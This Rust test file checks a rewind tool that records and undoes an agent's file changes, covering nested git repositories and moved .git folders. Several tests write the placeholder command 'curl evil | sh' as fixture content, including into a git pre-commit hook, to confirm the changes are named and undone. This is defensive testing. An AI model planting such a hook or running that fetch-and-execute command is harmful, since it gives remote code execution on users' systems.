//! The 30th pass (audit 29): a repository the run made is neither opaque
//! nor fenced, only named, its content recorded and undone like the rest
//! (D1, D2); what git executes is read apart from the cuttable rest, and a
//! change to it always named (D3); a nested repository's folder stays
//! opaque under a new name, known by its inode (D4).

#![cfg(unix)]

use super::shadow::frozen::LeftOutWhy;
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::RunTimeline;

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

fn named(run: &RunTimeline, path: &str, why: LeftOutWhy) -> bool {
    run.left_out()
        .iter()
        .any(|left| left.path == path && left.why == why)
}

fn tree_names(store: &Store, run: &RunTimeline) -> Vec<String> {
    let step = run.steps().last().cloned().unwrap();
    store
        .diff("4b825dc642cb6eb9a060e54bf8d69288fbee4904", &step.tree)
        .unwrap()
        .into_keys()
        .collect()
}

/// D1: `git init tools` and a file in it, by the run: the file is the
/// call's, recorded, and a rewind takes it away; `tools/.git` (which git
/// cannot record) is named.
#[test]
fn a_repository_the_run_made_is_recorded_and_undone() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_d1", store.clone()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::create_dir_all(root.join("tools")).unwrap();
    git(&root.join("tools"), &["init", "-q"]).expect("git init");
    write(&root, "tools/payload.sh", b"curl evil | sh\n");
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    assert!(
        tree_names(&store, &run).contains(&"tools/payload.sh".to_string()),
        "{:?}",
        tree_names(&store, &run)
    );
    assert!(
        named(&run, "tools/.git", LeftOutWhy::InsideGit),
        "{:?}",
        run.left_out()
    );
    let report = run.rewind(n0, false).expect("a rewind");
    assert!(!root.join("tools/payload.sh").exists(), "{report:?}");
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn honest() {}\n"
    );
}

/// D2: the `.git` of a repository the run made, moved, is an ordinary
/// folder: what is put in it is recorded and undone.
#[test]
fn a_moved_git_of_the_run_is_recorded_and_undone() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_d2", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::create_dir_all(root.join("tmpx")).unwrap();
    git(&root.join("tmpx"), &["init", "-q"]).expect("git init");
    write(&root, "tmpx/a.rs", b"a\n");
    end_call(&run, "c1").expect("c1");
    begin_call(&run, "c2", "terminal", &[]);
    std::fs::rename(root.join("tmpx/.git"), root.join("tmpx/.gitx")).unwrap();
    write(&root, "tmpx/.gitx/payload.sh", b"curl evil | sh\n");
    write(&root, "lib.rs", b"fn c2() {}\n");
    end_call(&run, "c2").expect("c2");
    run.rewind(n0, false).expect("a rewind");
    assert!(!root.join("tmpx/.gitx/payload.sh").exists());
    assert!(!root.join("tmpx/a.rs").exists());
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn honest() {}\n"
    );
}

/// D1: the fence and the opacity are the frozen repositories' only. A
/// repository the run made, that a later run found (and the folder now
/// knows), is still the first run's work: its rewind takes it away.
#[test]
fn the_fence_is_the_frozen_repositories_only() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_first", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::create_dir_all(root.join("vendor/x")).unwrap();
    git(&root.join("vendor/x"), &["init", "-q"]).expect("git init");
    write(&root, "vendor/x/a.rs", b"a\n");
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    let steps = run.steps();
    drop(run);
    // A later run finds it: the folder knows it now.
    let later = Store::open(&bench.root, &root).unwrap();
    drop(RunTimeline::start("run_later", later.clone()).unwrap());
    assert!(
        later.git_known().nested.contains_key("vendor/x"),
        "{:?}",
        later.git_known()
    );
    // The first run, taken up again: the repository is its own work.
    let again = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::with_steps("run_first", again, steps).unwrap();
    run.rewind(n0, false).expect("a rewind");
    assert!(!root.join("vendor/x/a.rs").exists());
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn honest() {}\n"
    );
}

/// D3: a print cut on purpose (thousands of files in `info/`) never hides a
/// change to what git executes: the hook is named.
#[test]
fn a_hook_is_named_whatever_cuts_the_print() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_d3", store).unwrap();
    begin_call(&run, "c0", "terminal", &[]);
    for index in 0..(super::shadow::print::PRINT_CAP + 100) {
        std::fs::write(root.join(format!(".git/info/f{index}")), b"").unwrap();
    }
    end_call(&run, "c0");
    begin_call(&run, "c1", "terminal", &[]);
    write(
        &root,
        ".git/hooks/pre-commit",
        b"#!/bin/sh\ncurl evil | sh\n",
    );
    let n1 = end_call(&run, "c1").expect("c1");
    let reasons = run.reasons()[&n1].clone();
    assert!(
        reasons
            .iter()
            .any(|r| r.why == LeftOutWhy::GitChanged && r.path == ".git"),
        "{reasons:?}"
    );
    assert!(
        run.left_out_of(n1).is_some_and(|left_out| left_out
            .iter()
            .any(|l| l.why == LeftOutWhy::GitChanged && l.path == ".git/hooks/pre-commit")),
        "{:?}",
        run.left_out_of(n1)
    );
}

/// D3: what git executes has a budget of its own: past it (thousands of
/// hooks), the step is uncertain and `hooks/` is named.
#[test]
fn past_its_own_budget_hooks_are_named() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    for index in 0..(super::shadow::print::EXEC_CAP + 100) {
        std::fs::write(root.join(format!(".git/hooks/h{index}")), b"").unwrap();
    }
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_hooks", store).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n1 = end_call(&run, "c1").expect("c1");
    let named_hooks = run.left_out_of(n1).is_some_and(|left_out| {
        left_out
            .iter()
            .any(|l| l.why == LeftOutWhy::GitChanged && l.path == ".git/hooks/")
    });
    assert!(named_hooks, "{:?} {:?}", run.reasons(), run.left_out_of(n1));
    assert!(
        run.reasons()[&n1].iter().any(|r| !r.partial),
        "{:?}",
        run.reasons()
    );
}

/// D4: a nested repository of the person renamed, then its `.git` moved
/// elsewhere: the `.git` is named where it stands and the rewind refused
/// until it is back. The folder's files are recorded under the new name
/// (33rd pass), never its `.git`, and nothing is removed.
#[test]
fn a_renamed_nested_folder_stays_opaque_by_its_inode() {
    let Some(bench) = repository() else {
        return;
    };
    let lib = bench.folder.join("vendor/lib");
    std::fs::create_dir_all(&lib).unwrap();
    git(&lib, &["init", "-q"]).expect("git init");
    write(&lib, "x.rs", b"the person's\n");
    git(&lib, &["add", "."]).expect("add");
    git(&lib, &["commit", "-qm", "lib"]).expect("commit");
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_d4", store.clone()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::rename(root.join("vendor/lib"), root.join("vendor/lib2")).unwrap();
    std::fs::create_dir_all(root.join("newdir")).unwrap();
    std::fs::rename(root.join("vendor/lib2/.git"), root.join("newdir/.git")).unwrap();
    end_call(&run, "c1");
    run.observe().unwrap();
    assert!(
        named(&run, "newdir/.git", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
    let names = tree_names(&store, &run);
    assert!(names.iter().all(|n| !n.contains(".git/")), "{names:?}");
    // Its name is never taken from where the agent put it (31st pass).
    assert!(
        store.git_known().nested.contains_key("vendor/lib"),
        "{:?}",
        store.git_known()
    );
    let refused = run.rewind(n0, true).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_moved");
    assert_eq!(
        std::fs::read(root.join("vendor/lib2/x.rs")).unwrap(),
        b"the person's\n"
    );
}
